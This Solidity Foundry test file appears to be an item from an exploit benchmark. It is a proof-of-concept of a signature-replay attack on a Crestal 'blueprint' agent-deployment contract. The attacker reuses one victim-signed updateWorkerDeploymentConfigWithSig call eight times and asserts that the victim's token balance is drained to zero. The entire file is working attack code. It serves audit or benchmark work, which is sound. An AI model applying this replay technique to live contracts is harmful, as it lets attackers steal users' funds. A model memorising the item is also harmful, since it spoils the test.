// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IERC20Mint_456_L00_r1 {
    function mint(address to, uint256 amount) external;
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

contract Exploit_456_L00_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    uint256 private constant COST = 100e18;
    uint256 private constant VICTIM_FUNDS = 1000e18;

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBEEF);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _setupVictim(victim);

        bytes32 projectId = keccak256("replay-project");
        string memory initialConfig = "initialConfig";
        string memory updatedConfig = "updatedConfig";
        string memory serverURL = "app.crestal.network";

        bytes32 requestID = _createAgent(victim, projectId, initialConfig, worker, serverURL);
        bytes memory sig = _signUpdate(projectId, updatedConfig, serverURL);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );

        for (uint256 i = 0; i < 8; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, updatedConfig, sig
            );
        }

        uint256 bal = IERC20Mint_456_L00_r1(address(mockToken)).balanceOf(victim);
        assertEq(bal, 0, "victim should be drained by signature replay");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupVictim(address victim) private {
        IERC20Mint_456_L00_r1 token = IERC20Mint_456_L00_r1(address(mockToken));
        token.mint(victim, VICTIM_FUNDS);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(
        address victim,
        bytes32 projectId,
        string memory initialConfig,
        address worker,
        string memory serverURL
    ) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, initialConfig, worker, serverURL, address(mockToken)
        );
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID, "proofBase64");
    }

    function _signUpdate(
        bytes32 projectId,
        string memory updatedConfig,
        string memory serverURL
    ) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, updatedConfig, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
